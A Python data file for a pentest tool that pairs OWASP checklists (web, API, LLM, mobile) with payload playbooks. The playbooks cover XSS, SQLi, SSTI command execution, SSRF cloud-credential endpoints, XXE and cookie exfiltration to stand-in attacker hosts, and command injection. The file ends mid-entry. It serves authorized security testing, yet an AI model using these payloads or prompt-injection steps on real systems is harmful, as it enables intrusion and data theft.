# Core data: OWASP frameworks + payload playbooks for the ROXX arsenal.

OWASP = {
 "top10-2021": {
   "title": "OWASP Top 10:2021 — Web Application Security Risks",
   "items": [
     ("A01-broken-access-control", "A01:2021 — Broken Access Control", "access-control,idor,bola",
      "Access control enforces policy so users cannot act outside their intended permissions. Failures typically lead to unauthorized information disclosure, modification, or destruction of data.",
      ["Test every object reference (IDOR/BOLA) across horizontal and vertical roles.", "Check forced browsing: missing auth on hidden endpoints, admin routes, HTTP verbs.", "Look for path traversal, missing function-level authorization, CORS misconfigurations.", "Try JWT/claim tampering, role parameter manipulation, and method override headers (X-HTTP-Method-Override)."]),
     ("A02-cryptographic-failures", "A02:2021 — Cryptographic Failures", "crypto,tls,secrets",
      "Failures related to cryptography (or its absence) lead to exposure of sensitive data — weak algorithms, missing encryption, hardcoded keys, deprecated protocols.",
      ["Identify sensitive data in transit and at rest; check TLS versions/ciphers.", "Search for hardcoded keys, weak hashing (MD5/SHA1), ECB mode, static IVs.", "Check cookie flags, token entropy, and password storage (bcrypt/argon2).", "Look for HTTP endpoints serving sensitive data and missing HSTS."]),
     ("A03-injection", "A03:2021 — Injection", "injection,sqli,xss,ssti",
      "Injection occurs when untrusted data is interpreted as code by a parser — SQL, NoSQL, OS command, ORM, LDAP, XPath, template engines, or the browser (XSS).",
      ["Enumerate every input: query, body, headers, cookies, path segments, WebSocket frames.", "Test SQLi (error/boolean/time/union), NoSQLi, SSTI, command injection, XSS by context.", "Use time-based and OOB techniques (Interactsh/Burp Collaborator) for blind cases.", "Verify whether WAF normalization can be bypassed with encodings and duplicate parameters."]),
     ("A04-insecure-design", "A04:2021 — Insecure Design", "design,business-logic,threat-model",
      "Insecure design is a broad category representing missing or ineffective control design — flaws in business logic and threat modelling rather than implementation bugs.",
      ["Model the business workflows and find steps that can be skipped, replayed, or reordered.", "Test race conditions on limits, coupons, refunds, voting, withdrawals.", "Challenge trust boundaries: can a user reach admin-only states?", "Look for missing rate limits on sensitive operations."]),
     ("A05-security-misconfiguration", "A05:2021 — Security Misconfiguration", "misconfig,defaults,headers",
      "Missing hardening, unnecessary features, default accounts, verbose errors, missing security headers, and permissive cloud settings.",
      ["Fuzz for debug endpoints, stack traces, directory listing, default credentials.", "Check security headers (CSP, HSTS, X-Frame-Options, X-Content-Type-Options).", "Enumerate exposed admin consoles, CI/CD, clouds, and storage buckets.", "Test CORS, error verbosity, HTTP verb handling, and open cloud storage."]),
     ("A06-vulnerable-outdated-components", "A06:2021 — Vulnerable and Outdated Components", "components,supply-chain,cve",
      "Components with known vulnerabilities, unsupported versions, or unpatched libraries weaken the whole application.",
      ["Fingerprint JS/CSS libs, server headers, framework versions.", "Map versions to CVEs (nuclei, searchsploit, vendor advisories).", "Test for known CVEs in WordPress plugins, npm packages, Java libs, etc.", "Check for exposed lockfiles, package.json, composer.lock, source maps."]),
     ("A07-identification-auth-failures", "A07:2021 — Identification and Authentication Failures", "auth,login,mfa",
      "Weaknesses in authentication and session management let attackers compromise passwords, keys, session tokens, or assume other users' identities.",
      ["Test credential stuffing/enumeration (rate limits, distinct responses, timing).", "Try weak/default passwords, password reset flaws, MFA bypasses.", "Inspect session token entropy, fixation, rotation on login/logout.", "Test OAuth/OIDC/SAML flows for redirect_uri, state, PKCE, and token validation issues."]),
     ("A08-software-data-integrity-failures", "A08:2021 — Software and Data Integrity Failures", "integrity,deserialization,ci-cd",
      "Code and infrastructure that does not protect against integrity violations — insecure deserialization, unsigned updates, untrusted CI/CD artifacts.",
      ["Look for insecure deserialization in cookies, tokens, message queues, APIs.", "Test for unsigned/weak update mechanisms and dependency confusion.", "Inspect CI/CD pipelines for secret exposure and untrusted pull_request_target usage.", "Check JWT signature verification and webhook signature validation."]),
     ("A09-logging-monitoring-failures", "A09:2021 — Security Logging and Monitoring Failures", "logging,monitoring,detection",
      "Without logging and monitoring, breaches cannot be detected, escalated, or investigated.",
      ["Test whether auth events, admin actions, and input validation failures are logged.", "Probe for log injection (CRLF), log4j/log injection, and missing alerting.", "Check for exposed logs (actuator, /logs, debug consoles).", "N/A for most proof-based reports — mention as defense-in-depth."]),
     ("A10-ssrf", "A10:2021 — Server-Side Request Forgery (SSRF)", "ssrf,cloud,metadata",
      "SSRF occurs when an application fetches a remote resource without validating the user-supplied URL, allowing access to internal services or cloud metadata.",
      ["Find URL/user-controlled inputs: webhooks, imports, image fetch, PDF render, link preview.", "Bypass allowlist with redirects, DNS rebinding, octal/IPv6, gopher, and embedded creds.", "Probe cloud metadata (AWS/GCP/Azure/Alibaba) and internal admin services.", "Try HTTP parsing discrepancies and header-based URL injection (Host, X-Forwarded-Host)."]),
   ]
 },
 "api-top10-2023": {
   "title": "OWASP API Security Top 10:2023",
   "items": [
     ("API1-bola", "API1:2023 — Broken Object Level Authorization", "api,idor,bola",
      "APIs expose endpoints that handle object identifiers; missing object-level authorization lets attackers access other users' objects.",
      ["Map every endpoint accepting an object ID (numeric, UUID, slug).", "Swap IDs horizontally, test nested routes, batch endpoints, and GraphQL node lookups.", "Try array/JSON wrapping to bypass filters (id[]= or {\"id\":...})."]),
     ("API2-broken-authentication", "API2:2023 — Broken Authentication", "api,auth,tokens",
      "Authentication mechanisms are often implemented incorrectly, allowing credential stuffing, brute force, or token forgery.",
      ["Test rate limiting, account lockout, and response differences on auth endpoints.", "Inspect token validation (JWT alg, expiry, revocation) and API key leakage.", "Check OAuth flows, MFA steps, and password reset on API routes."]),
     ("API3-bopla", "API3:2023 — Broken Object Property Level Authorization", "api,mass-assignment,exposure",
      "Object properties that users shouldn't access can be exposed or mass-assigned due to missing property-level authorization.",
      ["Fuzz request bodies with extra fields (role, isAdmin, balance, ownerId).", "Check response objects for sensitive fields (password hashes, tokens, internal IDs).", "Try PATCH/PUT with nested and forged properties."]),
     ("API4-unrestricted-resource-consumption", "API4:2023 — Unrestricted Resource Consumption", "api,dos,rate-limit",
      "APIs often expose operations that consume resources without limits — CPU, memory, SMS, emails, storage, third-party costs.",
      ["Test missing rate limits, pagination bounds, payload sizes, and file sizes.", "Look for expensive operations: PDF/Image processing, regex, zip extraction.", "Check per-account and per-IP limits and how they reset."]),
     ("API5-bfla", "API5:2023 — Broken Function Level Authorization", "api,privilege-escalation",
      "Missing or improper authorization at the function level lets users access other roles' endpoints.",
      ["Enumerate admin/internal methods and try them with low-privilege tokens.", "Test HTTP verb tampering (GET/POST/PUT/DELETE), path casing, and versions.", "Look for hidden endpoints in JS bundles, mobile apps, and API specs."]),
     ("API6-sensitive-business-flows", "API6:2023 — Unrestricted Access to Sensitive Business Flows", "api,business-logic,abuse",
      "Business flows can be abused at scale without proper limits — buying limited stock, ticket scalping, content scraping, referral abuse.",
      ["Identify flows with real-world value: purchase, signup, coupon, referral, messaging.", "Test automation resistance: CAPTCHA, device binding, velocity checks, idempotency.", "Try replay, parallel requests, and bypass of one-time tokens."]),
     ("API7-ssrf", "API7:2023 — Server Side Request Forgery", "api,ssrf,openapi",
      "SSRF in APIs can be enabled by user-controlled URL parameters, webhooks, or OpenAPI URLs.",
      ["Check webhook, import, callback, URL preview, document parsing features.", "Test redirects to internal hosts and cloud metadata via gopher/dict.", "Review exposed OpenAPI/Swagger specs for internal endpoints."]),
     ("API8-security-misconfiguration", "API8:2023 — Security Misconfiguration", "api,misconfig,cors,headers",
      "Missing hardening, improper CORS, verbose errors, open cloud buckets, and TLS weaknesses across API stacks.",
      ["Test CORS on API endpoints with arbitrary Origin + credentials.", "Look for stack traces, debug endpoints, open directories, exposed .env/.git.", "Check TLS, missing HSTS, and default API gateways (GraphQL playground, swagger-ui)."]),
     ("API9-improper-inventory", "API9:2023 — Improper Inventory Management", "api,inventory,versions",
      "Old API versions, staging/dev deployments, and undocumented endpoints stay exposed without governance.",
      ["Discover API versions (/v1,/v2,/v3, beta), subdomains, staging hosts, and old docs.", "Compare auth on old versions vs new; look for deprecated debug endpoints.", "Check for shadow APIs in mobile app traffic and JS bundles."]),
     ("API10-unsafe-consumption", "API10:2023 — Unsafe Consumption of APIs", "api,ssrf,supply-chain",
      "Developers often trust data from third-party APIs more than user input — failing to validate redirects, TLS, and responses.",
      ["Look for integrations calling third-party URLs with user-controlled data.", "Test webhook validation (signature, source IP, replay).", "Check for response data used as instruction/HTML without encoding (XSS, SSRF)."]),
   ]
 },
 "llm-top10": {
   "title": "OWASP Top 10 for LLM Applications",
   "items": [
     ("LLM01-prompt-injection", "LLM01:2025 — Prompt Injection", "ai,llm,agent",
      "User inputs alter an LLM's behavior, potentially exposing system prompts, tools, or backend data.",
      ["Test direct and indirect injection via uploaded docs, web pages, and tool outputs.", "Check whether untrusted content is delimited and treated as data, not instructions.", "Attempt tool invocation, data exfiltration, and policy bypass."]),
     ("LLM02-sensitive-information-disclosure", "LLM02:2025 — Sensitive Information Disclosure", "ai,llm,leak",
      "LLMs may reveal sensitive information through training data, system prompts, or tool results.",
      ["Probe for system prompt leakage, PII memorization, and API key exposure.", "Test whether retrieval responses include other tenants' data.", "Look for verbose error messages and debug modes."]),
     ("LLM03-supply-chain", "LLM03:2025 — Supply Chain", "ai,supply-chain",
      "Risks from third-party models, datasets, plugins, and dependencies that may be tampered or vulnerable.",
      ["Verify model sources and dataset provenance.", "Inspect plugins/MCP servers for excessive permissions.", "Check dependency and model version pinning."]),
     ("LLM04-data-model-poisoning", "LLM04:2025 — Data and Model Poisoning", "ai,poisoning",
      "Manipulated pre-training, fine-tuning, or embedding data introduces backdoors or biases.",
      ["Test whether user-supplied data can be ingested into training or RAG corpora.", "Probe for trigger-based backdoor responses.", "Review data validation and filtering controls."]),
     ("LLM05-improper-output-handling", "LLM05:2025 — Improper Output Handling", "ai,xss,ssrf",
      "LLM output is passed to downstream components without validation — enabling XSS, SSRF, command injection, or SQLi.",
      ["Check whether model output is rendered as HTML or executed as code.", "Trace output to browsers, shells, SQL, and tool calls.", "Test markdown/HTML rendering and link previews."]),
     ("LLM06-excessive-agency", "LLM06:2025 — Excessive Agency", "ai,agent,tools",
      "LLM-based agents with excessive functionality, permissions, or autonomy can take damaging actions.",
      ["Map available tools and permissions; test whether the agent can exceed intended scope.", "Check for human-in-the-loop on destructive actions.", "Verify authorization of agent-initiated requests."]),
     ("LLM07-system-prompt-leakage", "LLM07:2025 — System Prompt Leakage", "ai,prompt",
      "System prompts may contain sensitive instructions, secrets, or logic that should not be exposed.",
      ["Try prompt injection patterns to extract system prompts.", "Review whether prompts contain credentials or hidden business rules.", "Test multi-language and encoding tricks."]),
     ("LLM08-vector-embedding-weaknesses", "LLM08:2025 — Vector and Embedding Weaknesses", "ai,rag,embeddings",
      "Weaknesses in RAG and embedding systems can lead to data leakage, poisoning, or cross-tenant access.",
      ["Test tenant isolation in vector stores.", "Try embedding inversion and document poisoning.", "Check access control on retrieved chunks."]),
     ("LLM09-misinformation", "LLM09:2025 — Misinformation", "ai,hallucination",
      "LLMs can generate authoritative-sounding false content that misleads users.",
      ["Check whether outputs are presented as verified facts without disclaimers.", "Test for hallucinated links/packages (slopsquatting).", "Review grounding and citation controls."]),
     ("LLM10-unbounded-consumption", "LLM10:2025 — Unbounded Consumption", "ai,dos,cost",
      "Uncontrolled LLM usage leads to denial of service, cost explosion, or model theft.",
      ["Test rate limits, token limits, and concurrency.", "Look for prompt amplification and infinite tool loops.", "Check billing/quota controls and model extraction defenses."]),
   ]
 },
 "mobile-top10": {
   "title": "OWASP Mobile Top 10",
   "items": [
     ("M1-improper-credential-usage", "M1 — Improper Credential Usage", "mobile,auth",
      "Hardcoded credentials, insecure storage, or improper handling of API keys in mobile apps.", ["Inspect APK/IPA for hardcoded keys and endpoints.", "Test credential storage in shared prefs, Keychain, logs."]),
     ("M2-inadequate-supply-chain", "M2 — Inadequate Supply Chain Security", "mobile,supply-chain",
      "Insecure third-party libraries, SDKs, and build pipelines in mobile apps.", ["Check outdated SDKs and known CVEs.", "Look for malicious or over-privileged SDKs."]),
     ("M3-insecure-auth", "M3 — Insecure Authentication/Authorization", "mobile,auth",
      "Weak auth flows, missing server-side checks, or improper session handling in mobile apps.", ["Test API authz independent of the client.", "Try biometric bypass and token replay."]),
     ("M4-insufficient-input-output", "M4 — Insufficient Input/Output Validation", "mobile,injection",
      "Unvalidated input or unsafe output handling in mobile apps (SQLi, WebView XSS, deep links).", ["Test deep links, intent redirection, WebView bridges.", "Try exported components and content providers."]),
     ("M5-insecure-communication", "M5 — Insecure Communication", "mobile,tls",
      "Missing TLS pinning, cleartext traffic, or weak TLS configuration in mobile apps.", ["Check network security config, cleartext endpoints.", "Test certificate pinning bypass on a lab device."]),
     ("M6-inadequate-privacy", "M6 — Inadequate Privacy Controls", "mobile,privacy",
      "Excessive collection or leakage of personal data by mobile apps.", ["Inspect permissions and third-party telemetry.", "Check clipboard, logs, screenshots, and backup exposure."]),
     ("M7-insufficient-binary-protections", "M7 — Insufficient Binary Protections", "mobile,reverse",
      "Weak obfuscation, anti-tamper, and root/jailbreak detection in mobile apps.", ["Check for debuggable builds, symbols, and hardcoded secrets.", "Verify root detection can be bypassed in lab testing."]),
     ("M8-security-misconfiguration", "M8 — Security Misconfiguration", "mobile,misconfig",
      "Insecure platform configurations, exported components, and debug settings.", ["Test exported activities/services/providers.", "Check backup flags, FILE_PROVIDER, and WebView settings."]),
     ("M9-insecure-data-storage", "M9 — Insecure Data Storage", "mobile,storage",
      "Sensitive data stored in plaintext or world-readable locations on the device.", ["Inspect SQLite, prefs, files, logs, and caches.", "Check Keychain/Keystore access levels."]),
     ("M10-insufficient-cryptography", "M10 — Insufficient Cryptography", "mobile,crypto",
      "Weak or misused cryptography in mobile apps — hardcoded keys, ECB, custom crypto.", ["Check for hardcoded encryption keys and broken modes.", "Test whether encrypted data can be replayed/decrypted."]),
   ]
 },
}


PAYLOADS = {
"xss": ("Cross-Site Scripting (XSS) Payload Playbook", "xss,client-side,injection", r"""
**Contexts to test:** HTML body, attribute (double/single/unquoted), URL/href, script block, JS string, CSS, markdown, JSON response rendered by JS.

**Basic probes**
```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
'><svg onload=alert(1)>
{{7*7}}<script>alert(1)</script>
javascript:alert(1)
```

**Attribute breakouts**
```html
" autofocus onfocus=alert(1) x="
' onmouseover=alert(1) x='
" onpointerenter=alert(1) style="position:fixed;inset:0
```

**Tag/context mutations**
```html
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><style><!--</style><img hid=1 src=x onerror=alert(1)>
<iframe srcdoc="<script>alert(parent.origin)</script>">
```

**DOM sinks:** `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, `location`, `jQuery.html()`, `angular.element`, `v-html`, `dangerouslySetInnerHTML`, `hydration` mismatches.

**Sanitizer bypass notes**
- mXSS via `<noscript>`, SVG/MathML mutation, DOMPurify version quirks, namespace confusion.
- `javascript:` survives some allowlists — try whitespace/control chars: `java\tscript:`, `\u0000javascript:`.
- CSP bypass: JSONP endpoints, Angular libraries, base-uri hijack, dangling markup.
- Exfil: `fetch('//attacker/?'+document.cookie)`, image beacon, `navigator.sendBeacon`.

**Validation:** prove script execution with a harmless marker (`alert(document.domain)`), screenshot, include exact request/response. For blind/stored XSS note the trigger path and victim role.
"""),

"sqli": ("SQL Injection Payload Playbook", "sqli,injection,database", r"""
**Detection probes (append to parameter)**
```
'
"
''
`
')
"))
'))--
' OR '1'='1
' AND 1=1--
' AND 1=2--
1' ORDER BY 1--
1' ORDER BY 100--
```

**DB-specific**
- MySQL: `' AND SLEEP(5)-- -`, `' UNION SELECT @@version,user(),database()-- -`, `' AND EXTRACTVALUE(1,concat(0x7e,version()))-- -`
- MSSQL: `'; WAITFOR DELAY '0:0:5'--`, `' AND 1=CONVERT(int,@@version)--`
- PostgreSQL: `'; SELECT pg_sleep(5)--`, `' AND CAST(version() AS int)=1--`
- Oracle: `' AND 1=(SELECT 1 FROM dual WHERE dbms_pipe.receive_message('x',5)=1)--`
- SQLite: `' AND randomblob(100000000)--`, `' UNION SELECT sqlite_version()--`

**Auth bypass**
```
admin'--
' OR 1=1--
' OR '1'='1'/* 
" OR ""="
admin' AND '1'='1
```

**WAF/encoding tricks:** mixed case, inline comments `/**/`, URL double-encoding, unicode escapes, `%00`, parameter pollution (`id=1&id=2`), JSON body operators.

**NoSQL (Mongo)**
```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$regex":"^adm"},"password":{"$gt":""}}
{"$where":"sleep(5000) || true"}
```

**Tools:** sqlmap (`-u ... --batch --level=5 --risk=3 --dbs`), Burp Intruder, custom time-based scripts. Always confirm the DBMS and stop at proof of read access — do not dump user data.
"""),

"ssti": ("Server-Side Template Injection (SSTI) Payload Playbook", "ssti,injection,template", r"""
**Detection polyglots**
```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{7*'7'}}
${{<%[%'"}}%\.
```

**Engine fingerprints**
- **Jinja2 (Python):** `{{7*7}}` → 49; `{{config}}`, `{{''.__class__.__mro__[1].__subclasses__()}}`
- **Twig (PHP):** `{{7*7}}` → 49 but `${7*7}` no; `{{_self.env.registerUndefinedFilterCallback("exec")}}` (older)
- **Tornado:** `{{7*7}}` works, `{% import os %}{{os.popen('id').read()}}`
- **Freemarker (Java):** `${7*7}`, `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
- **Velocity (Java):** `#set($x=7*7)$x`
- **Spring EL:** `${7*7}`, `*{T(java.lang.Runtime).getRuntime().exec('id')}`
- **Thymeleaf:** `[[${7*7}]]`, `__${...}__::.x`
- **Handlebars/Node:** `{{#with "s" as |string|}}...`
- **EJS:** `<%= 7*7 %>`, `<%= global.process.mainModule.require('child_process').execSync('id') %>`
- **Pug:** `#{7*7}`
- **Smarty:** `{$smarty.version}`, `{php}echo 'id';{/php}` (old)
- **ERB (Ruby):** `<%= 7*7 %>`, `<%= system('id') %>`
- **Groovy:** `${7*7}`, `${"id".execute().text}`

**Where to test:** URL path/query, JSON values, headers (User-Agent, Referer), filenames, email templates, PDF generators, error pages, invoice/notification templates, subject lines.

**Validation:** use `7*7` mathematical proof first; escalate only to the minimum read-only command (id/hostname) and avoid destructive payloads.
"""),

"ssrf": ("Server-Side Request Forgery (SSRF) Payload Playbook", "ssrf,cloud,metadata", r"""
**Where:** URL params (`url=`, `next=`, `image=`, `webhook=`, `callback=`, `proxy=`, `feed=`, `import=`), file uploads by URL, PDF/HTML renderers, link previews, Open Graph fetchers, XML/SVG external entities, webhooks.

**Basic probes**
```
http://127.0.0.1:80
http://localhost:22
http://[::1]/
http://2130706433/
http://0x7f000001/
http://0177.0.0.1/
http://127.0.0.1.nip.io/
http://169.254.169.254/latest/meta-data/
```

**Bypass encodings**
- Decimal, octal, hex, IPv6-mapped, DNS wildcard services (nip.io, sslip.io, xip.io).
- Userinfo trick: `http://expected.com@127.0.0.1/`
- Fragment/backslash/CRLF: `http://127.0.0.1%23@allowed.com`, `http://allowed.com\@127.0.0.1`
- Open redirect chaining: `https://allowed.com/redirect?url=http://127.0.0.1/`
- `gopher://`, `dict://`, `file:///etc/passwd`, `ftp://`, `ldap://`

**Cloud metadata endpoints**
- AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (IMDSv2 needs token PUT)
- GCP: `http://metadata.google.internal/computeMetadata/v1/` + `Metadata-Flavor: Google`
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` + `Metadata: true`
- DigitalOcean: `http://169.254.169.254/metadata/v1/`
- Alibaba: `http://100.100.100.200/latest/meta-data/`
- Oracle: `http://192.0.0.192/opc/v1/`
- Kubernetes: `http://kubernetes.default.svc/api/v1/namespaces/default/secrets`

**Validation:** DNS callback (Interactsh/Burp Collaborator) for blind SSRF; time-based diff; fetch a harmless internal-only endpoint as proof. Do not access other customers' data.
"""),

"xxe": ("XML External Entity (XXE) Payload Playbook", "xxe,xml,injection", r"""
**Classic file read**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

**OOB exfil (blind)**
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.tld/evil.dtd"> %xxe;]>
```
evil.dtd:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.tld/?x=%file;'>">
%eval; %exfil;
```

**Other vectors:** SVG (`<svg xmlns=...><text>&xxe;</text></svg>`), DOCX/XLSX/PPTX (`word/document.xml`, `xl/sharedStrings.xml`), SOAP, RSS, SAML, XInclude (`<xi:include href="file:///etc/passwd" parse="text"/>`), PHP expect, parameter entities, UTF-7/UTF-16 encodings, JSON-to-XML conversion endpoints.

**Blind detection:** error-based, DNS/HTTP callback, out-of-band FTP. Check for parser differences by trying DTD in fields usually not XML (XML-RPC, file import).

**Validation:** prove file read with a harmless file (`/etc/hostname`) or OOB DNS hit. Do not read secrets beyond proof.
"""),

"command-injection": ("OS Command Injection Payload Playbook", "cmdi,rce,os-command", r"""
**Separators & substitutions**
```
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id
%0d%0a id
```

**Common blind/time techniques**
```
; sleep 5
| ping -c 5 127.0.0.1
$(sleep 5)
`nslookup attacker.tld`
& nslookup attacker.tld &
```

**Windows-specific**
```
& timeout /t 5
| ping -n 5 127.0.0.1
& whoami
%COMSPEC% /c id
```

**Bypassing filters:** quote splitting (`i""d`), variable expansion (`$IFS`, `${PATH:0:1}`), wildcards (`/???/??`), newline injection in headers/mail, argument injection (`--output=/tmp/x`), `$@`, `%0a`.

**Where:** ping/traceroute diagnostics, DNS lookup, image/convert, git clone, backup, archive extraction, filename fields, template names, CI runners, webhooks.

**Validation:** prove with `id`/`whoami` output or OOB DNS hit; do not run destructive commands. Report exact injection point and context.
"""),

"lfi-rfi": ("Local/Remote File Inclusion Playbook", "lfi,rfi,traversal", r"""
**Traversal probes**
```
../../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
%2e%2e/%2e%2e/etc/passwd
..\/..\/..\/etc/passwd
```

**PHP wrappers**
```
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
php://input
data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOz8+
expect://id
phar://./upload.jpg
zip://./upload.jpg%23shell
```

**Log/session poisoning (lab only):** LFI → access log (`/var/log/apache2/access.log`), SSH auth log, `/proc/self/environ`, session file paths (`/var/lib/php/sessions/sess_<PHPSESSID>`).

**Windows files:** `C:\Windows\win.ini`, `C:\boot.ini`, `..\..\..\Windows\System32\drivers\etc\hosts`.

**RFI:** `?file=http://attacker/evil.txt` — test inclusion of a remote harmless file (e.g. `<?php echo 7*7; ?>`).

**Validation:** read `/etc/passwd` on Linux or `win.ini` on Windows; minimal proof only.
"""),

"open-redirect": ("Open Redirect Payload Playbook", "redirect,url,client-side", r"""
**Common parameters:** `next, url, redirect, redirect_uri, return, returnUrl, callback, continue, dest, destination, target, to, r, u, link, goto, checkout_url, success_url, cancel_url`.

**Payload patterns**
```
//evil.com
/\evil.com
/\evil.com/
https://evil.com
https://expected.com@evil.com
https://evil.com?expected.com
https://expected.com.evil.com
https://evil.com%2f.expected.com
///evil.com
////evil.com
https:%2f%2fevil.com
https://evil.com/%0d%0a
java\tscript:alert(1)
```

**Bypass ideas:** `@` userinfo, backslashes normalized by browsers, unicode/fullwidth dots, dot-segment `/..//evil.com`, scheme-relative, data URI, allowlist substring (`evil.com` in `expected.com.evil.com` or query `?x=expected.com`), double URL encoding, whitespace/control chars.

**Impact chaining:** OAuth redirect_uri → token theft; password reset → account takeover; email verification; SSO; SSRF via redirect.

**Validation:** demonstrate redirect Location to a domain you control (e.g. `https://example.org`). Avoid phishing content.
"""),

"jwt": ("JWT Attack Playbook", "jwt,auth,tokens", r"""
**Inspection:** decode header/payload (`base64url -d`), check `alg`, `kid`, `jku`, `x5u`, `typ`, claims (`sub`, `role`, `exp`, `aud`, `iss`).

**Attack classes**
1. **alg none:** set header `{"alg":"none","typ":"JWT"}` and drop signature (variants: `None`, `NONE`, `nOnE`).
2. **Algorithm confusion (RS256→HS256):** sign with the public key as HMAC secret.
3. **Weak HMAC secret:** crack with hashcat (`-m 16500 jwt.txt wordlist`), jwt_tool.
4. **kid injection:** path traversal/command injection/SQLi in `kid`, e.g. `../../dev/null`, `|id`, or kid used in database lookup.
5. **jku/x5u abuse:** host attacker JWKS; ensure library trusts it without allowlist.
6. **Claim tampering:** change `sub`, `role`, `email`, `is_admin`, remove `exp`; test if signature is verified at all.
7. **JWK embedded:** `{"jwk":{...}}` trusted by library.
8. **Token confusion:** accept access token as id token, cross-audience use, refresh token misuse.
9. **No expiry/revocation:** replay after logout/password change.

**Tools:** jwt_tool, jwt-cracker, hashcat, Burp JWT Editor.

**Validation:** show access to another user's/role's data with a modified token. Minimal proof.
"""),

"oauth": ("OAuth 2.0 / OIDC Attack Playbook", "oauth,oidc,auth,redirect", r"""
**Checks**
- `redirect_uri`: open redirect, prefix/suffix match bypass (`https://app.com.evil.com`, `https://app.com@evil.com`, `https://app.com/cb/../evil`), wildcard suffix, path traversal, `localhost`/custom scheme abuse, missing exact-match.
- `state`: missing/static → CSRF/account linking attacks.
- `PKCE`: missing, `plain` downgrade, code verifier not checked.
- `response_type`: token/credential in fragment, hybrid flows.
- `scope`: escalation (`admin`, `openid profile email`), requested scope not validated.
- `client_id`/`client_secret`: leaked in JS/mobile, multiple redirect URIs, client credential brute force.
- **Token handling:** code reuse, audience/issuer validation, long-lived tokens, refresh token rotation, `id_token` signature/`alg` checks.
- **Account linking:** link attacker identity by email, pre-account takeover, unverified email.
- **Logout/SSO:** IdP-initiated logout CSRF.

**Tools:** Burp OAuth plugin, oauth-tester, custom proxies.

**Validation:** steal own token via redirect chain or bypass scope; never target others' accounts.
"""),

"graphql": ("GraphQL Attack Playbook", "graphql,api", r"""
**Discovery:** `/graphql`, `/graphiql`, `/api/graphql`, `/v1/graphql`, `__typename`, `IntrospectionQuery`, GET/POST differences.

**Tests**
- Introspection enabled → dump schema (`graphql-cop`, `clairvoyance` if disabled).
- Field suggestions leak hidden fields even with introspection off.
- **BOLA/IDOR:** node(id:), object IDs, nested connections, batch queries via aliases.
- **Authz:** mutations without role checks, admin fields (`users`, `auditLogs`).
- **Injection:** SQLi/NoSQLi in args, GraphQL injection in filters, OS command in resolvers.
- **DoS limits:** deeply nested queries, recursive fragments, alias-batching, huge `first:`/`limit:` values.
- **Info leak:** error messages with stack traces, debug mode, `__schema` details.
- **CSRF:** GET mutations, form-encoded POST without CSRF token.
- **Batching:** JSON array queries bypass rate limit; `@defer`/`@stream` amplification.

**Tools:** graphql-cop, InQL, GraphQL Voyager, Burp.

**Validation:** prove accessing another user's object or invoking unauthorized mutation; include query + response.
"""),

"cors": ("CORS Misconfiguration Playbook", "cors,client-side,access-control", r"""
**What to test:** any API returning `Access-Control-Allow-Origin` (ACAO) with `Access-Control-Allow-Credentials: true`.

**Probe origins:** `Origin: https://evil.com`, `null`, `https://sub.target.com`, `https://target.com.evil.com`, `https://target.com:evil.com`, arbitrary scheme.

**Bug classes**
- Origin reflection with credentials → any site reads authenticated data.
- Wildcard `*` with credentials (invalid combo but misconfigs exist).
- Trusted subdomain with XSS → takeover → read data.
- `null` origin allowed → sandboxed iframe exploit.
- Pre-flight bypass: missing `Access-Control-Allow-Methods` validation.
- Regex/prefix/suffix allowlist weaknesses.

**Validation:** show a cross-origin JS snippet (or curl output) returning `Access-Control-Allow-Origin: https://evil.com` + `Allow-Credentials: true` on an authenticated endpoint with sensitive data.
"""),

"http-request-smuggling": ("HTTP Request Smuggling Playbook", "http-smuggling,cache,proxy", r"""
**Classes:** CL.TE, TE.CL, TE.TE, CL.0, H2.CL, H2.TE, H2.CL.0, response queue poisoning, client-side desync.

**Detection tips**
- Use HTTP/1.1 raw tooling (Burp Repeater with "Update Content-Length" off), `h2c` upgrade, HTTP/2 downgrade.
- Timeouts on malformed CL/TE; differential reactions between front-end and back-end.
- Headers to play with: `Transfer-Encoding: chunked`, `Content-Length`, obfuscations (`Transfer-Encoding : chunked`, duplicate headers, `\r\n` quirks, TE.CL with chunk extensions).
- Tools: Burp HTTP Request Smuggler extension, `smuggler.py` (defparam), `h2cSmuggler`.

**CL.TE template**
```
POST / HTTP/1.1
Host: target
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
(adjust padding to front-end/back-end behavior)

**Impact:** poison next user's request/response, bypass auth, cache poisoning, credential theft.

**Validation:** prove desync via a harmless follow-up request being affected (e.g. your own marker). Do not attack other users.
"""),

"cache-poisoning": ("Web Cache Poisoning & Deception Playbook", "cache,poisoning,headers", r"""
**Find unkeyed inputs:** headers the cache ignores (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Origin`, `X-Host`, `Forwarded`, `X-Forwarded-Port`), query params, cookies, locale headers, method overrides.

**Techniques**
- Fat GET (body on GET), parameter cloaking (`?a=1&a=2`, encoded `&`), `;` delimiters.
- Unkeyed query parameters reflected in HTML (XSS via cache), `utm_*` handling.
- Host header poisoning → cache serves attacker host/links.
- Cache deception: add `.css`/`.js`/`.jpg` to authenticated URLs → cache stores private data.
- `Vary`-header confusion, cache key normalization, `X-Original-URL` / `X-Rewrite-URL`.

**Tools:** Burp Param Miner, Web Cache Vulnerability Scanner (wcvs).

**Validation:** poison a page for your own request only (unique cache key), show the reflected payload; clean up / wait for TTL if needed.
"""),

"file-upload": ("File Upload Attack Playbook", "file-upload,rce,bypass", r"""
**Test matrix**
